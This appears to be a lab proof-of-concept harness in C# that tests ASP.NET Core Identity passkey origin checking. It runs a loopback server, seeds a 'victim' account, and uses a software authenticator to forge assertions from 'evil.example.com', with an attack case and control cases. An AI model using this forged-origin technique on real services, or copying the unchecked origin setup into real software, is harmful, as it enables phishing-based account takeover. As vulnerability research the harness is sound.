using System.Net;
using System.Net.Http.Json;
using System.Text;
using System.Text.Json;
using Microsoft.AspNetCore.Identity;

var strict = Environment.GetEnvironmentVariable("L44_STRICT") == "1";
var serverDomain = Environment.GetEnvironmentVariable("L44_SERVERDOMAIN");

var builder = WebApplication.CreateBuilder(args);
builder.WebHost.ConfigureKestrel(k => k.Listen(IPAddress.Loopback, 5467));
builder.Logging.SetMinimumLevel(LogLevel.Warning);
builder.Services.AddAuthentication(o =>
{
    o.DefaultScheme = IdentityConstants.ApplicationScheme;
    o.DefaultSignInScheme = IdentityConstants.ExternalScheme;
}).AddIdentityCookies();
builder.Services.AddIdentityCore<PocoUser>().AddSignInManager().AddDefaultTokenProviders();
builder.Services.AddSingleton<LabUserStore>();
builder.Services.AddSingleton<IUserStore<PocoUser>>(sp => sp.GetRequiredService<LabUserStore>());
builder.Services.AddSingleton<IUserPasskeyStore<PocoUser>>(sp => sp.GetRequiredService<LabUserStore>());
builder.Services.AddSingleton<IUserSecurityStampStore<PocoUser>>(sp => sp.GetRequiredService<LabUserStore>());
builder.Services.Configure<IdentityPasskeyOptions>(o =>
{
    if (strict)
    {
        o.ValidateOrigin = ctx => ValueTask.FromResult(ctx.Origin == "https://example.com");
    }
    if (!string.IsNullOrEmpty(serverDomain)) o.ServerDomain = serverDomain;
});
var app = builder.Build();

app.MapPost("/lab/register/options", async (HttpContext ctx, UserManager<PocoUser> um, SignInManager<PocoUser> sm, string user) =>
{
    var u = await um.FindByNameAsync(user.ToUpperInvariant());
    if (u is null) return Results.NotFound("user");
    var optionsJson = await sm.MakePasskeyCreationOptionsAsync(new PasskeyUserEntity { Id = u.Id, Name = u.UserName, DisplayName = u.UserName });
    return Results.Content(optionsJson, "application/json");
});
app.MapPost("/lab/register/attest", async (HttpContext ctx, UserManager<PocoUser> um, SignInManager<PocoUser> sm) =>
{
    using var sr = new StreamReader(ctx.Request.Body);
    var json = await sr.ReadToEndAsync();
    try
    {
        var result = await sm.PerformPasskeyAttestationAsync(json);
        if (!result.Succeeded) return Results.Json(new { ok = false, error = result.Failure?.Message,  });
        var u = await um.FindByIdAsync(result.UserEntity!.Id);
        var storeResult = await um.AddOrUpdatePasskeyAsync(u!, result.Passkey!);
        return Results.Json(new { ok = storeResult.Succeeded, stored = storeResult.Succeeded });
    }
    catch (Exception e) { return Results.Json(new { ok = false, error = e.GetType().Name + ": " + e.Message }); }
});
app.MapPost("/lab/assert/options", async (UserManager<PocoUser> um, SignInManager<PocoUser> sm, string user) =>
{
    var u = await um.FindByNameAsync(user.ToUpperInvariant());
    if (u is null) return Results.NotFound("user");
    var optionsJson = await sm.MakePasskeyRequestOptionsAsync(u);
    return Results.Content(optionsJson, "application/json");
});
app.MapPost("/lab/assert/signin", async (HttpContext ctx, SignInManager<PocoUser> sm) =>
{
    using var sr = new StreamReader(ctx.Request.Body);
    var json = await sr.ReadToEndAsync();
    try
    {
        var r = await sm.PasskeySignInAsync(json);
        return Results.Json(new { ok = r.Succeeded, requiresTwoFactor = r.RequiresTwoFactor, lockedOut = r.IsLockedOut });
    }
    catch (Exception e) { return Results.Json(new { ok = false, error = e.GetType().Name + ": " + e.Message }); }
});

app.MapPost("/lab/assert/perform", async (HttpContext ctx, SignInManager<PocoUser> sm) =>
{
    using var sr = new StreamReader(ctx.Request.Body);
    var json = await sr.ReadToEndAsync();
    try
    {
        var ar = await sm.PerformPasskeyAssertionAsync(json);
        return Results.Json(new { ok = ar.Succeeded, error = ar.Failure?.Message });
    }
    catch (Exception e) { return Results.Json(new { ok = false, error = e.GetType().Name + ": " + e.Message }); }
});

await app.StartAsync();
Console.WriteLine("L44_SERVER_STARTED http://127.0.0.1:5467 strict=" + strict + " serverDomain=" + (serverDomain ?? "null"));

var store = app.Services.GetRequiredService<LabUserStore>();
store.Seed(new PocoUser { Id = "11111111-1111-1111-1111-111111111111", UserName = "victim" });

using var handler = new SocketsHttpHandler { AllowAutoRedirect = false };
using var client = new HttpClient(handler) { BaseAddress = new Uri("http://127.0.0.1:5467"), Timeout = TimeSpan.FromSeconds(30) };

async Task<(int Status, string Body, string Cookies)> Post(string path, string? host, string? origin, string? cookie, string? body)
{
    using var req = new HttpRequestMessage(HttpMethod.Post, path);
    if (host is not null) req.Headers.Host = host;
    if (origin is not null) req.Headers.TryAddWithoutValidation("Origin", origin);
    if (cookie is not null) req.Headers.TryAddWithoutValidation("Cookie", cookie);
    if (body is not null) req.Content = new StringContent(body, Encoding.UTF8, "application/json");
    using var resp = await client.SendAsync(req);
    var cookies = "";
    if (resp.Headers.TryGetValues("Set-Cookie", out var sc))
    {
        cookies = string.Join("; ", sc.Select(v => v.Split(';')[0]));
    }
    return ((int)resp.StatusCode, await resp.Content.ReadAsStringAsync(), cookies);
}

string host = "example.com";
var auth = new SoftwareAuthenticator();

// registration
var regOpts = await Post($"/lab/register/options?user=victim", host, "https://example.com", null, null);
Console.WriteLine($"REG_OPTIONS status={regOpts.Status} cookies={(regOpts.Cookies.Length > 0)}");
using var ro = JsonDocument.Parse(regOpts.Body);
var challenge = ro.RootElement.GetProperty("challenge").GetString()!;
var rpId = ro.RootElement.GetProperty("rp").GetProperty("id").GetString()!;
Console.WriteLine($"REG_CHALLENGE_LEN={challenge.Length} RPID={rpId}");
var attestJson = auth.BuildAttestation(challenge, rpId, "https://example.com");
var reg = await Post("/lab/register/attest", host, "https://example.com", regOpts.Cookies, attestJson);
Console.WriteLine("REG_RESULT status=" + reg.Status + " body=" + reg.Body);

var cases = new (string name, string origin, string? originHeader, bool crossOrigin, bool expectOk)[]
{
    ("legit",                "https://example.com",      "https://example.com",      false, true),
    ("attack_evil_origin",   "https://evil.example.com", "https://evil.example.com", false, true),
    ("ctl_mismatch_header",  "https://evil.example.com", "https://other.example.com",false, false),
    ("ctl_crossorigin_true", "https://evil.example.com", "https://evil.example.com", true,  false),
    ("ctl_no_origin_header", "https://evil.example.com", null,                       false, false),
};

int counter = 10;
foreach (var c in cases)
{
    counter += 2;
    // diagnostic assertion
    var optsA = await Post($"/lab/assert/options?user=victim", host, null, null, null);
    using var odA = JsonDocument.Parse(optsA.Body);
    var chA = odA.RootElement.GetProperty("challenge").GetString()!;
    var rpA = odA.RootElement.GetProperty("rpId").GetString()!;
    var assertionA = auth.BuildAssertion(chA, rpA, c.origin, c.crossOrigin, "11111111-1111-1111-1111-111111111111", (uint)counter);
    var perf = await Post("/lab/assert/perform", host, c.originHeader, optsA.Cookies, assertionA);
    // sign-in attempt (fresh options/state)
    var optsB = await Post($"/lab/assert/options?user=victim", host, null, null, null);
    using var odB = JsonDocument.Parse(optsB.Body);
    var chB = odB.RootElement.GetProperty("challenge").GetString()!;
    var rpB = odB.RootElement.GetProperty("rpId").GetString()!;
    var assertionB = auth.BuildAssertion(chB, rpB, c.origin, c.crossOrigin, "11111111-1111-1111-1111-111111111111", (uint)(counter + 1));
    var res = await Post("/lab/assert/signin", host, c.originHeader, optsB.Cookies, assertionB);
    Console.WriteLine($"CASE {c.name} expectOk={c.expectOk} perform={perf.Body} signin={res.Body}");
}

await app.StopAsync();
Console.WriteLine("DONE");
